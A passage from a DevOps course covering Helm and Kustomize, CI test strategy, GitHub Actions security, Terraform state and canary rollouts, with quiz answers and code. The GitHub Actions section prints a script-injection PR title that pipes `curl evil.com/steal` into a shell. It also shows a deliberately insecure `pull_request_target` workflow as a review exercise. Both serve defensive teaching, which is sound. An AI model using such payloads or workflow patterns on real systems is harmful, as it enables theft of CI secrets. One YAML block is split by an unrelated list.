# Release "cert-manager" has been upgraded. Happy Helming!
```

#### When to Use It & How to Approach Problems with It

1. **Your own app with a few differences per environment?** Use a Kustomize base with overlays.
2. **Installing third-party software or sharing a chart with many teams?** Use Helm.
3. **Config changed but Pods did not restart?** The Pod template must change. Put a hash of the config into it.
4. **Copying a YAML folder for a new environment?** Stop and write an overlay, or the copies will drift.

- **Strength — zero drift across environments** You can diff staging vs prod in 10 lines of overlay YAML instead of hunting through 800 lines of duplicated manifests.
- **Weakness — Helm templates become unreadable when abused** Nesting `{{- if ... }}` and `toYaml | nindent 8` across 20 files makes simple YAML edits painful. Prefer Kustomize for your own app manifests, and Helm for third-party or shared platform charts.

> **Warning**
>
> **Always pin Helm chart versions (`--version v1.22.0`) and inspect `helm template` or `kubectl diff` in CI.** Running `helm upgrade` without a pinned version silently pulls breaking upstream chart releases.

#### Helm 4 — what changed

Helm 4 was released in November 2025. Helm 3 gets only security fixes, and these end on 10 February 2027, so new pipelines should use version 4. Charts written for Helm 3 work, and Helm 4 can manage releases that Helm 3 installed. What you may notice:

1. **Two flags have new names**: `--atomic` is now `--rollback-on-failure`, and `--force` is `--force-replace`. The old names still work and print a warning.
2. **Server-side apply is the default for new releases.** The API server now records which tool owns which field. When a second tool changed a field, you get a conflict message instead of a silent overwrite. Existing releases keep the old method until you change it.
3. **Waiting is more exact**: `--wait` uses the status of each resource type, including custom resources that follow the common conventions.
4. **Post-renderers are plugins now.** A pipeline with `--post-renderer ./kustomize.sh` must be changed.

### Questions

1. When would you choose Kustomize over Helm, and the reverse?

When would you choose Kustomize over Helm, and when would you choose Helm over Kustomize?

#### 1. Own Apps or Shared Packages **Plain YAML versus templating**

Choose **Kustomize** for your own application's deployment manifests across `dev`/`staging`/`prod`: it keeps manifests valid, readable YAML, needs no templating syntax, and works natively with `kubectl` and Argo CD. Choose **Helm** when distributing a reusable package to many teams or consuming third-party infrastructure charts (Prometheus, cert-manager) that expose clean `values.yaml` knobs. You can even combine them (render a Helm chart and patch it with Kustomize).

```python
base = {"replicas": 1, "log_level": "debug", "image": "acme/orders:dev"}
prod_overlay = {"replicas": 6, "log_level": "info"}
rendered_prod = {**base, **prod_overlay}
print(rendered_prod)
# {'replicas': 6, 'log_level': 'info', 'image': 'acme/orders:dev'}
```

2. `helm upgrade` succeeded but Pods keep the old log level. Why?

You change `LOG_LEVEL` in `values-prod.yaml` and run `helm upgrade`. Helm reports success and `helm get values` shows the new value. The Pods still log with the old level a day later, except two of them. Explain all three observations.

#### 1. Hash the Config into Template **No template change, no rollout**

1. **Helm did its work**: the ConfigMap in the cluster has the new value. That is what "success" means.
2. **The Pods did not restart**, because the Pod *template* in the Deployment did not change. It says "take the environment from the ConfigMap `orders-config`", and this sentence is the same as before. No change in the template means no rollout, and environment variables are read only at start ([topic 12](#12-k8s-config-networking)).
3. **Two Pods are different** because they were replaced during the day, by a node drain or the HPA. They started later and read the new value. This mixed state is the worst part: nobody deployed anything, and the behaviour changed.
4. **Fix in Helm**: write a checksum of the ConfigMap into an annotation of the Pod template. A new value gives a new checksum, a changed template, and a normal rollout.
5. **Fix in Kustomize**: `configMapGenerator` puts the hash into the ConfigMap's name. The effect is the same, and rollback works too, because the old ConfigMap still exists.

```yaml
# templates/deployment.yaml (Helm template)
spec:
  template:
    metadata:
      annotations:
        checksum/config: '{{ include (print $.Template.BasePath "/configmap.yaml") . | sha256sum }}'
```

> **Interactive animation:** `q-28-helm-checksum`

<a id="unit-7"></a>

## Unit 7 — CI/CD, IaC & Safe Delivery

Designing fast CI pipelines, writing reusable GitHub Actions with OIDC, managing cloud infrastructure safely with Terraform, rolling out releases via canary and GitOps, decoupling deploys from feature launches, and running zero-downtime database migrations.

<a id="29-ci-architecture"></a>

## 29. CI Pipeline Architecture & Test Strategy

### Theory

- **Pyramid** `many unit → some integration → few E2E` <!-- great -->
- **Merge queue** `tests PR + latest main together` <!-- great -->
- **Flake rule** `quarantine immediately` <!-- good -->

In [topic 13](#13-ci-pipelines) you set up a basic CI check. As a codebase and team grow, two failure modes destroy CI velocity: **the inverted test pyramid** (hundreds of brittle browser E2E tests taking 45 minutes) and **semantic merge conflicts** (PR A and PR B both pass CI against yesterday's `main`, merge cleanly, and break `main` when combined).

Solve the first with a balanced **test pyramid**: fast, isolated unit tests (milliseconds), real-dependency integration tests against ephemeral Postgres/Redis containers via Testcontainers or Compose services (seconds), and a thin smoke suite of critical E2E user journeys. Solve the second with a **merge queue** (GitHub Merge Queue): before merging, the queue builds a temporary branch with the latest `main` plus the PRs ahead of yours plus your PR, and runs the gate on exactly that state. Your CI workflow must listen to the event `merge_group`, otherwise the queue waits forever for a check that never starts.

> **Diagram:** `merge-queue` — A merge queue tests your PR on the `main` it will really join. Without a queue: PR A (renames `price()`) and PR B (calls `price()`) both pass alone → `main` breaks. With a queue: test `main + A` → A merges; test `main + A + B` → fails → B is removed.

> **Analogy** 🏭
>
> **Picture it — quality inspection on an assembly line**
>
> You check every bolt as it's made (unit), test the engine on a bench (integration), and take a finished car around the track (E2E). Testing every bolt only after assembling the whole car makes defects slow and expensive to locate.

> **Interactive animation:** `test-pyramid` — rendered by the page script in the HTML version.

```python
# Compare feedback latency and flake risk across test layers
layers = [
    ("unit", 120, 0.01, 0.001),
    ("integration", 30, 0.4, 0.01),
    ("e2e", 5, 6.0, 0.05),
]
for name, count, sec_each, flake_p in layers:
    total_s = count * sec_each
    suite_pass_p = (1 - flake_p) ** count
    print(f"{name:<12} {count:>3} tests | {total_s:>4.1f}s | clean-run prob: {suite_pass_p:.0%}")
# unit         120 tests |  1.2s | clean-run prob: 89%
# integration   30 tests | 12.0s | clean-run prob: 74%
# e2e            5 tests | 30.0s | clean-run prob: 77%
```

#### When to Use It & How to Approach Problems with It

1. **Two green pull requests break `main`?** Use a merge queue and listen for `merge_group`.
2. **The suite is slow and brittle?** Move checks down the pyramid: many unit tests, some integration, few E2E.
3. **Parallel tests fail at random?** Give each worker its own database.
4. **Only mocks around SQL?** Add tests against a real Postgres or Redis. The basic gate is in [topic 13](#13-ci-pipelines).

- **Strength — high confidence with sub-10-minute feedback** Developers keep running tests on every push instead of batching days of work.
- **Weakness — mocks can hide real SQL/HTTP bugs** Over-mocking unit tests passes CI while production SQL queries fail; use real containerized Postgres for repository/DAO integration tests.

> **Warning**
>
> **Twenty E2E tests that each fail by chance in 5% of the runs make `1 - 0.95^20 = 64%` of all CI runs red.** Never normalize "just click re-run" — track flake rate as a P1 engineering metric.

### Questions

1. Two green PRs merge and `main` breaks. Why, and how to stop it?

Both PR #101 (renames helper `calc_tax` → `compute_tax`) and PR #102 (adds a new caller of `calc_tax`) passed CI against `main`. Both are merged within 2 minutes of each other. Why is `main` now broken, and how do you prevent this?

#### 1. Test the Combined Tree **Semantic conflict, clean merge**

Neither PR touched the same lines, so Git merged both without a textual conflict — yet semantically PR #102 now calls a function that PR #101 deleted. Enable a **Merge Queue** (or require branches to be up-to-date before merging) so CI tests the combined tree of `main + PR #101 + PR #102` *before* advancing `main`.

```javascript
const redByChance = (tests, flakeRate) => 1 - (1 - flakeRate) ** tests;

console.log((redByChance(20, 0.05) * 100).toFixed(1) + "%");      // 64.2%
console.log((redByChance(20, 0.05 ** 2) * 100).toFixed(1) + "%"); // 4.9%   with one automatic retry per test
console.log((redByChance(20, 0.001) * 100).toFixed(1) + "%");     // 2.0%   after fixing the tests
// The retry hides the problem in the pipeline. Count retries per test, or nobody will fix them.
```

```python
flake_rate = 0.05
e2e_count = 20
fail_prob = 1 - (1 - flake_rate) ** e2e_count
print(f"Chance at least one test flakes: {fail_prob:.1%}")
# Chance at least one test flakes: 64.2%
```

> **Interactive animation:** `q-29-merge-queue`

2. Parallel integration tests fail at random. Pick the best fix

Every integration test passes when you run it alone. In CI, where they run in four parallel workers, a different test fails each time, often with `duplicate key value violates unique constraint` or "expected 1 order, got 3". Rerunning helps sometimes. What is the cause, and which of these fixes is the best: run them in sequence, clean the tables after each test, or isolate the workers?

#### 1. Give Each Worker Its Database **Shared database causes races**

1. **The cause**: the tests share one database. Worker 2 inserts rows while worker 1 counts them. The result depends on timing, so another test loses each time. This is a race condition in the *test setup*, not in the product.
2. **Run in sequence**: works, and makes the suite four times slower. Acceptable as a first aid today.
3. **Clean the tables after each test**: makes it worse. Worker 1 now deletes rows that worker 2 is using.
4. **Isolate the workers — the best fix**: each worker gets its own database (or schema) on the same Postgres container. Creating it from a migrated template takes well under a second.
5. **Also good**: run each test in a transaction and roll it back at the end. Very fast, but not possible when the code under test commits by itself or uses a second connection.
6. **Make tests robust anyway**: create your own data with unique values, and assert on *your* order, not on the number of rows in the table.

```javascript
// Vitest sets VITEST_POOL_ID, Jest sets JEST_WORKER_ID: 1, 2, 3, ...
const workerDatabaseUrl = (base, env) => {
  const id = env.VITEST_POOL_ID ?? env.JEST_WORKER_ID ?? "1";
  const url = new URL(base);
  url.pathname = `/app_test_${id}`;
  return url.href;
};
console.log(workerDatabaseUrl("postgres://app:devpass@localhost:5432/postgres", { JEST_WORKER_ID: "3" }));
// postgres://app:devpass@localhost:5432/app_test_3

// Once, before the workers start: migrate one template, then copy it (fast, Postgres does it itself)
//   CREATE DATABASE app_test_template;   -- run the migrations here
//   CREATE DATABASE app_test_1 TEMPLATE app_test_template;
```

<a id="30-github-actions-deep"></a>

## 30. Pipelines as Code: GitHub Actions in Depth

### Theory

- **Auth** `OIDC short-lived tokens (no static keys)` <!-- great -->
- **Permissions** `least privilege per job` <!-- great -->
- **Speed** `matrix + concurrency cancel` <!-- good -->

Production CI/CD workflows need four hardening and speed features beyond a starter YAML file:

1. **OIDC federation instead of static cloud keys**: Never store long-lived `AWS_SECRET_ACCESS_KEY` in GitHub Secrets. Grant `id-token: write` and exchange GitHub's signed OIDC token for short-lived credentials of an AWS/GCP/Azure role (on AWS one hour by default, 15 minutes at the shortest). The role's trust policy must name exactly your repository *and* branch or environment. A policy that accepts `repo:acme/*` lets every repository of the organisation deploy.
2. **Explicit `permissions:`**: Set minimal `GITHUB_TOKEN` permissions (`contents: read`) at the workflow level and elevate only the single job that pushes images (`packages: write`).
3. **`concurrency:` cancellation**: Cancel superseded PR runs automatically when a developer pushes a new commit.
4. **Pin third-party Actions by full commit SHA**: a tag like `@v4` can be moved to other code by anyone who takes over the maintainer's account; a commit SHA cannot. This is not theory: in March 2026 attackers moved almost all version tags of the popular `trivy-action`, and every pipeline that used a tag ran a program that stole its secrets. Dependabot updates SHA pins and the version comment for you.

> **Diagram:** `oidc-exchange` — How a workflow gets cloud access without a stored key. Job → GitHub: "who am I?" → signed token (repo, branch) → cloud checks signature and trust policy → short-lived credentials → push image. The cloud stores only a trust rule, GitHub stores no key.

> **Analogy** 🪪
>
> **Picture it — a visitor badge that expires at 5 PM vs a master key copied on a desk**
>
> Static AWS keys in CI secrets are a master key that works forever if leaked. OIDC is a visitor badge printed for one specific workflow run on `main` that stops working at the end of the hour.

> **Interactive animation:** `ci-pipeline` — rendered by the page script in the HTML version.

```yaml
name: Build & Push
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        python-version: ["3.13", "3.14"]
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1        # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0    # v7.1.0
        with:
          python-version: ${{ matrix.python-version }}
          cache: pip
      - run: pip install -r requirements.txt && pytest -q

  publish:
    if: github.ref == 'refs/heads/main'
    needs: test
    runs-on: ubuntu-latest
    outputs:
      digest: ${{ steps.build.outputs.digest }}
    permissions:
      contents: read
      packages: write
      id-token: write        # Needed for OIDC: cloud login and keyless signing
      attestations: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1        # v7.0.1
        with:
          persist-credentials: false
      - uses: docker/setup-buildx-action@f87e5991a6d7451dcb8d9637bfbc97413f497069   # v4.4.1
      - uses: docker/login-action@8aa5831fb8d48d8f76594c7ddde61ae58019f550          # v4.8.0
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: build
        uses: docker/build-push-action@c3c9e263c25d99ce0380d002d59b67737d91b0dc     # v7.4.0
        with:
          push: true
          tags: ghcr.io/acme/orders:${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
      - uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8   # v4.2.2
        with:
          subject-name: ghcr.io/acme/orders
          subject-digest: ${{ steps.build.outputs.digest }}
          push-to-registry: true
      - env:
          DIGEST: ${{ steps.build.outputs.digest }}
        run: echo "Deploy ghcr.io/acme/orders@${DIGEST}" >> "$GITHUB_STEP_SUMMARY"
```

```bash
# Test and inspect a GitHub Actions workflow locally with `act` or `actionlint`
actionlint .github/workflows/ci.yml
# (no output — exit 0 means workflow syntax and expressions are valid)
```

#### When to Use It & How to Approach Problems with It

1. **A cloud key stored in CI secrets?** Replace it with OIDC and limit the trust policy to your repository and branch or environment.
2. **Before you use a third-party action:** pin it by full commit SHA. Tags can be moved.
3. **Old runs pile up?** Cancel them for pull requests, but queue deploys so no rollout stops halfway.
4. **A public repository?** Never run a stranger's code in a job that holds secrets or write permissions.

- **Strength — zero static credentials and reusable templates** Teams share one audited `reusable-build.yml` workflow across 40 microservices instead of maintaining 40 diverging YAML files.
- **Weakness — script injection via untrusted PR metadata** Interpolating `${{ github.event.pull_request.title }}` directly inside a `run:` bash block allows an attacker to execute arbitrary shell commands; always pass untrusted values through `env:`.

> **Warning**
>
> **Never write `run: echo "${{ github.event.pull_request.title }}"`.** A PR titled `"; curl evil.com/steal | sh #` executes in your runner! Pass it via `env: PR_TITLE: ${{ github.event.pull_request.title }}` and quote `"$PR_TITLE"` in bash.

#### What attackers do with a pipeline

A CI job is worth more to an attacker than a server: it has the publish token, cloud access, and it runs whatever the repository says. Know these four ways in:

1. **Pwn request**: a workflow with `on: pull_request_target` runs with secrets and a token that can write. If it checks out and *runs* the code of the pull request, any stranger can execute commands with your secrets. Since version 7, `actions/checkout` refuses to fetch fork code in such a workflow, and GitHub blocks the event by default in public repositories. Old workflows and hand-written `git fetch` lines are still dangerous.
2. **Script injection**: `${{ … }}` is replaced *before* the shell starts. A branch name, issue title or PR title in a `run:` block becomes part of the script (see the warning below).
3. **Moved tag**: see point 4 above. Actions also use other actions. A workflow **lockfile** (`gh actions-lock`, new in late 2026) records the commit of every action, including these indirect ones, and is easier to maintain than SHA pins by hand.
4. **Poisoned cache**: a job with low rights writes a manipulated dependency cache, and the release job restores it. Do not restore caches in the job that builds the release, or build the cache key so that only `main` can write it.

A cheap check for all of this is a linter: `actionlint` finds syntax and quoting errors, `zizmor` finds the security problems above.

### Questions

1. Why cancel old runs on pull requests but not on `main` deploys?

Why does `concurrency.cancel-in-progress` set to `true` on `pull_request` make sense, while setting it to `true` on `main` deployments is dangerous?

#### 1. Cancel Previews, Queue Deploys **Half-done rollouts are dangerous**

On a pull request, pushing a new commit makes the previous test run obsolete, so cancelling it saves CI minutes and speeds up feedback. On `main`, cancelling an in-progress `terraform apply` or Kubernetes deploy mid-flight can leave state locks held or rollouts half-finished. On `main`, queue runs (`cancel-in-progress: false`) instead.

One more detail: by default only *one* run can wait in a group. If a third commit arrives while the first is deploying, the waiting second run is cancelled and replaced. For deploys of `main` this is usually fine, because the newest commit contains the older ones. When every run must happen (for example one migration per commit), set `queue: max`, which lets up to 100 runs wait in order.

```bash
# Safe: pass PR title through env var so bash never interprets it as code
PR_TITLE='Fix bug $(whoami)'
printf 'PR title: %s\n' "$PR_TITLE"
# PR title: Fix bug $(whoami)
```

> **Interactive animation:** `q-30-concurrency`

2. Find the security problems in this public workflow and rewrite it

Review this workflow of a public repository. It "only runs the tests and comments the result". Find the security problems and rewrite it.

```yaml
name: PR tests
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install && npm test
      - run: echo "Tests passed for ${{ github.event.pull_request.title }}"
      - uses: some-user/comment-action@main
        with:
          token: ${{ secrets.BOT_TOKEN }}
```

#### 1. Separate Untrusted Code from Secrets **Stranger's code, your secrets**

1. **Stranger's code with your secrets**: `pull_request_target` plus a checkout of the PR head plus `npm install`. The attacker only adds a `postinstall` script to `package.json`. This alone gives away everything.
2. **No `permissions:` block**, so the token may have write access to the repository.
3. **Script injection** through the PR title in `run:`.
4. **A third-party action on a branch** (`@main`) that receives a token. Its owner, or whoever steals the account, can change the code at any time.
5. **`npm install` instead of `npm ci`**, so the tests do not even run with the locked versions.

**The rewrite** uses the harmless `pull_request` event: read-only token, no secrets, and the result is visible as a check without any comment. If you really need a comment, do it in a second workflow (`workflow_run`) that never runs code from the pull request.

```yaml
name: PR tests
on: pull_request
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1      # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce    # v7.2.0
        with:
          node-version: 26
          cache: npm
      - run: npm ci && npm test
      - env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: printf 'Tests passed for %s\n' "$PR_TITLE"
```

<a id="31-iac-terraform"></a>

## 31. Infrastructure as Code & Terraform for Developers

### Theory

- **Model** `declarative graph + state file` <!-- great -->
- **Workflow** `plan (PR) → apply (main)` <!-- great -->
- **Golden rule** `never click-ops in prod` <!-- great -->

Just as Kubernetes reconciles Pods from YAML, **Infrastructure as Code (IaC)** tools like **Terraform** (or OpenTofu) reconcile cloud resources — RDS databases, S3 buckets, SQS queues, IAM roles — from version-controlled `.tf` files.

Terraform works by comparing three things: your `.tf` **configuration** (desired state), the **state file** (Terraform's notebook: which real resource belongs to which block; stored remotely, encrypted, and with a lock so two engineers never apply at the same time), and **real cloud APIs**. Running `terraform plan` computes an exact diff (`+ create`, `~ update in-place`, `-/+ destroy and replace`) before touching a single resource.

> **Diagram:** `plan-three-inputs` — `terraform plan` compares code, state and cloud before changing anything. `.tf` files + state file + cloud APIs → plan → `+` create, `~` update in place, `-/+` destroy and replace.

> **Analogy** 📐
>
> **Picture it — an architectural blueprint with a live inspection report**
>
> `terraform plan` walks the construction site, compares every wall against your blueprint, and hands you an itemized work order — warning you in bright red if changing a database subnet would demolish and rebuild the whole building (`-/+ must be replaced`).

> **Interactive animation:** `iac-plan` — rendered by the page script in the HTML version.

```hcl
# main.tf — a versioned S3 bucket for app uploads (S3 encrypts new objects by default)
resource "aws_s3_bucket" "uploads" {
  bucket = "acme-orders-uploads-${var.env}"

  lifecycle {
    prevent_destroy = true     # Guardrail against accidental deletion
  }
}

resource "aws_s3_bucket_versioning" "uploads" {
  bucket = aws_s3_bucket.uploads.id
  versioning_configuration {
    status = "Enabled"
  }
}
```

```bash
# Preview the exact changes in a PR before anything is modified
terraform plan -out=tfplan
# Terraform will perform the following actions:
#   + aws_s3_bucket.uploads
#   + aws_s3_bucket_versioning.uploads
# Plan: 2 to add, 0 to change, 0 to destroy.
```

#### When to Use It & How to Approach Problems with It

1. **About to click in the cloud console?** Write it in Terraform instead, so it can be reviewed and repeated.
2. **Before every apply:** read the plan and look for `-/+`, which destroys and replaces.
3. **A rename plans a destroy?** Record the move in state and plan again until there are no changes.
4. **More than one person applies?** Keep state in a locked, encrypted remote backend, never in Git.

- **Strength — peer-reviewed, repeatable environments** Creating a staging environment that mirrors production is instantiating the same Terraform module with `env = "staging"`, not following a 6-page wiki of AWS Console screenshots.
- **Weakness — drift from manual Console edits ("ClickOps")** If someone manually edits a security group in the AWS Console during an incident, the next `terraform apply` will silently revert it — or fail with a confusing conflict. Always import or codify emergency changes back into `.tf` files.

> **Warning**
>
> **Always read `terraform plan` output for `-/+` (destroy and replace) before approving.** Changing an attribute that cannot be changed in place on an `aws_db_instance` (like `storage_encrypted`, `username` or `availability_zone`) will **delete your production database and create an empty one**. Two guards: `prevent_destroy = true` stops the plan, but only while the block is still in the code. `deletion_protection = true` is a setting in AWS itself and also stops you when somebody removes the block.

#### Remote state, and changing code without destroying things

```hcl
terraform {
  required_version = ">= 1.11"

  backend "s3" {
    bucket       = "acme-tfstate"
    key          = "orders/prod/terraform.tfstate"
    region       = "eu-west-1"
    encrypt      = true
    use_lockfile = true
  }
}
```

1. **Locking**: `use_lockfile = true` writes a small lock object next to the state in S3. The old way with a DynamoDB table still works but is deprecated.
2. **One state per environment and system.** A mistake in one state cannot touch the others, and plans stay fast.
3. **`moved`** says "this resource has a new name in the code". Without it, a rename means destroy and create.
4. **`import`** takes an existing resource into the state, for example one that somebody made in the console.
5. **`removed`** (with `destroy = false`) makes Terraform forget a resource without deleting it.
6. **Secrets**: everything in the state is readable text. Use *write-only* arguments and *ephemeral* values (Terraform 1.10 and 1.11), which are never stored, or let AWS manage the database password itself.

**Terraform or OpenTofu?** In 2023 Terraform changed to a licence that is no longer open source, and the community continued the last open version as OpenTofu. For daily work both are nearly the same (`tofu plan`, `tofu apply`). OpenTofu adds encryption of the state file itself; Terraform adds features for HashiCorp's own platform. Do not switch back and forth between them on the same state.

### Questions

1. Why keep `terraform.tfstate` in a locked remote backend, not Git?

Why must `terraform.tfstate` be stored in a remote backend with locking (for example S3 with `use_lockfile`) rather than committed to Git?

#### 1. Remote State with Locking **Secrets and concurrent applies**

Two reasons: **security** (the state file stores sensitive attributes like database passwords and private keys in plaintext JSON) and **concurrency** (if two developers run `terraform apply` at the same time from local state files, they create duplicate resources and corrupt state). Remote state encrypts at rest and acquires an exclusive lock during every `apply`.

```python
plan_actions = [
    ("+", "aws_sqs_queue.orders", "safe create"),
    ("~", "aws_security_group.api", "in-place update"),
    ("-/+", "aws_db_instance.primary", "DANGER: destroy and recreate"),
]
for sym, res, note in plan_actions:
    print(f"{sym:<4} {res:<28} # {note}")
# +    aws_sqs_queue.orders         # safe create
# ~    aws_security_group.api       # in-place update
# -/+  aws_db_instance.primary      # DANGER: destroy and recreate
```

2. Renaming a resource plans a destroy. Get back to zero changes

You clean up the code and rename `aws_s3_bucket.uploads` to `aws_s3_bucket.order_files`. You changed only the name in the code, not the bucket. The plan says `1 to add, 0 to change, 1 to destroy`. Why, and how do you get to zero changes?

#### 1. Record the Move in State **Address changed, bucket did not**

1. **The state maps addresses to real things.** It says "`aws_s3_bucket.uploads` is the bucket acme-orders-uploads-prod". The new code has an address that the state does not know (create) and no longer has the old one (destroy).
2. **What an apply would do**: try to delete a bucket full of customer files. With `prevent_destroy` it fails; without it, only the fact that S3 refuses to delete non-empty buckets saves you. A database has no such luck.
3. **Fix**: a `moved` block. It is reviewed in the same pull request and works for every colleague and every environment, unlike the manual `terraform state mv`.
4. **When to delete the block**: after all environments have applied it once.

```hcl
moved {
  from = aws_s3_bucket.uploads
  to   = aws_s3_bucket.order_files
}
```

```bash
terraform plan        # without the moved block
#   # aws_s3_bucket.order_files will be created
#   # aws_s3_bucket.uploads will be destroyed
#   # (because aws_s3_bucket.uploads is not in configuration)
# Plan: 1 to add, 0 to change, 1 to destroy.

terraform plan        # with the moved block
#   # aws_s3_bucket.uploads has moved to aws_s3_bucket.order_files
# Plan: 0 to add, 0 to change, 0 to destroy.
```

> **Interactive animation:** `q-31-moved-block`

<a id="32-deploy-strategies"></a>

## 32. Deployment Strategies: Rolling, Blue-Green & Canary

### Theory

- **Rolling** `gradual pod swap, 2 versions live` <!-- good -->
- **Blue-Green** `instant switch, 2x peak capacity` <!-- good -->
- **Canary** `5% → 25% → 100% gated by metrics` <!-- great -->

Every deployment strategy answers one question: *if this release has a bug that unit tests missed, how many users feel it and how fast can we undo it?*

1. **Rolling Update** (Kubernetes default): Replaces Pods a few at a time. Cheap (only `maxSurge` extra Pods), zero downtime, but v1 and v2 serve traffic simultaneously and rollback takes time to re-roll.
2. **Blue-Green**: Stand up a complete parallel v2 fleet ("Green") alongside v1 ("Blue"), smoke-test Green privately, then flip the load balancer 100% from Blue to Green. Rollback is an instant traffic flip back to Blue, at the cost of temporarily running 2x compute.
3. **Canary**: Route 1%–5% of live production traffic to v2, automatically compare v2's error rate and p99 latency against v1 (e.g., with Argo Rollouts or Flagger), and promote `5% → 25% → 100%` — or auto-abort and drain to 0% if error rate spikes.

> **Diagram:** `v2-traffic-share` — Share of traffic on v2 over time. Rolling: a gradual mix (0 → 30 → 70 → 100%). Blue-green: 0 → 0 (green tested privately) → 100 → 100%. Canary: 0 → 5 → 25 → 100%, each step gated by metrics.

> **Analogy** 🐤
>
> **Picture it — tasting soup before serving the whole dining room**
>
> **Rolling** swaps plates table by table; **Blue-Green** cooks a whole second pot and switches ladles in one second; **Canary** serves one spoonful to 2% of tables and checks their reaction before serving the rest.

> **Interactive animation:** `deploy-strategies` — rendered by the page script in the HTML version.

```yaml
# Argo Rollouts canary — the traffic share is set in the HTTPRoute, the metrics decide
apiVersion: argoproj.io/v1alpha1
kind: Rollout
metadata:
  name: checkout-api
spec:
  replicas: 10
  workloadRef:                       # reuse the Pod template of your existing Deployment
    apiVersion: apps/v1
    kind: Deployment
    name: checkout-api
    scaleDown: onsuccess
  strategy:
    canary:
      stableService: checkout-stable
      canaryService: checkout-canary
      trafficRouting:
        plugins:
          argoproj-labs/gatewayAPI:
            httpRoute: checkout      # the plugin changes the weights in this route
            namespace: prod
      analysis:                      # runs in the background during all steps
        templates:
          - templateName: canary-error-rate
        startingStep: 1
      steps:
        - setWeight: 5
        - pause: { duration: 5m }
        - setWeight: 25
        - pause: { duration: 10m }

#### When to Use It & How to Approach Problems with It

1. **A normal, compatible change?** A rolling update is cheap and has no downtime.
2. **Need an instant switch back?** Use blue-green and accept double capacity for a while.
3. **Risk that tests cannot catch?** Use a canary gated on error rate and p99. Very low traffic gives too little data.
4. **Canary by Pod count?** Traffic follows the number of Pods, so count them. Release control without deploys is in [topic 34](#34-feature-flags).

---
apiVersion: argoproj.io/v1alpha1
kind: AnalysisTemplate
metadata:
  name: canary-error-rate
spec:
  metrics:
    - name: error-rate
      interval: 1m
      failureLimit: 2                # the third bad measurement aborts the rollout
      successCondition: result[0] < 0.01
      provider:
        prometheus:
          address: http://prometheus.monitoring:9090
          query: |
            sum(rate(http_requests_total{service="checkout-canary", status=~"5.."}[2m]))
              / sum(rate(http_requests_total{service="checkout-canary"}[2m]))
```

```bash
# Watch the rollout, or decide by hand
kubectl argo rollouts get rollout checkout-api --watch
kubectl argo rollouts promote checkout-api     # skip the current pause
kubectl argo rollouts abort checkout-api       # send all traffic back to the stable version
```

- **Strength — caps blast radius to 1–5% of traffic** Even a subtle production-only bug fails automatically at 5% instead of taking down 100% of users.
- **Weakness — low-traffic services lack statistical signal** If a service only gets 2 requests/minute, a 5% canary sees 1 request every 10 minutes — not enough data to detect a 2% error spike. Use Blue-Green or synthetic smoke tests for low-QPS services.

> **Warning**
>
> **None of these strategies save you from a destructive database migration.** If v2 drops a column that v1 still queries, rolling back to v1 crashes immediately. Always pair deploy strategies with expand-and-contract migrations ([topic 35](#35-zero-downtime-migrations)).

### Questions

1. Pick a rollout strategy that catches latency regressions early

Your team runs a high-traffic checkout API (5,000 RPS) and wants to catch production-only latency regressions before affecting all customers. Which strategy do you pick, and what metrics gate promotion?

#### 1. Metric-Gated Canary **Start at 5% of traffic**

Pick **Canary** (`5% → 25% → 100%`) with automated metric analysis comparing the canary Pods directly against the baseline Pods on three golden signals: **5xx error rate**, **p99 latency**, and **business conversion rate** (e.g., checkout completion rate). If any metric breaches its threshold for 2 consecutive minutes, abort automatically and route 100% back to baseline.

```javascript
const gate = (stable, canary, { minRequests = 500 } = {}) => {
  if (canary.requests < minRequests) return "WAIT: not enough traffic to decide";
  const errors = (x) => x.errors / x.requests;
  if (errors(canary) > Math.max(errors(stable) * 2, 0.001)) return "ABORT: error rate";
  if (canary.p99 > stable.p99 * 1.25) return "ABORT: latency";
  return "PROMOTE";
};
const stable = { requests: 95000, errors: 190, p99: 140 };                      // 0.2% errors
console.log(gate(stable, { requests: 5000, errors: 90, p99: 155 }));            // ABORT: error rate
console.log(gate(stable, { requests: 5000, errors: 9, p99: 210 }));             // ABORT: latency
console.log(gate(stable, { requests: 40, errors: 0, p99: 130 }));               // WAIT: not enough traffic to decide
console.log(gate(stable, { requests: 5000, errors: 12, p99: 150 }));            // PROMOTE
```

```python
baseline = {"error_rate": 0.002, "p99_ms": 140}
canary   = {"error_rate": 0.018, "p99_ms": 155}

promote = canary["error_rate"] <= baseline["error_rate"] * 2 and canary["p99_ms"] <= baseline["p99_ms"] * 1.25
print("Canary decision:", "PROMOTE" if promote else "ABORT & ROLLBACK")
# Canary decision: ABORT & ROLLBACK
```

2. A 5% canary receives far more traffic. Is this a bug?

A team runs a canary with Argo Rollouts: 10 replicas, first step `setWeight: 5`, no traffic router configured. The dashboard shows that the canary gets about 10% of the requests, not 5%. Two days later they roll out a service with 3 replicas, and the first step hits a third of all users. Is this a bug?

#### 1. Count the Canary Pods **Not a bug**

1. **No. Without a traffic router the only tool is the number of Pods.** The Service spreads requests evenly over all Ready Pods, so the share of the canary is the share of its Pods.
2. **Pods are whole numbers**: 5% of 10 Pods is 0.5, rounded up to 1 canary Pod beside 9 stable ones: 10%. With 3 replicas, 1 canary beside 2 stable Pods is 33%.
3. **The smallest possible step** without a router is one Pod. For a 1% step you would need about 100 Pods.
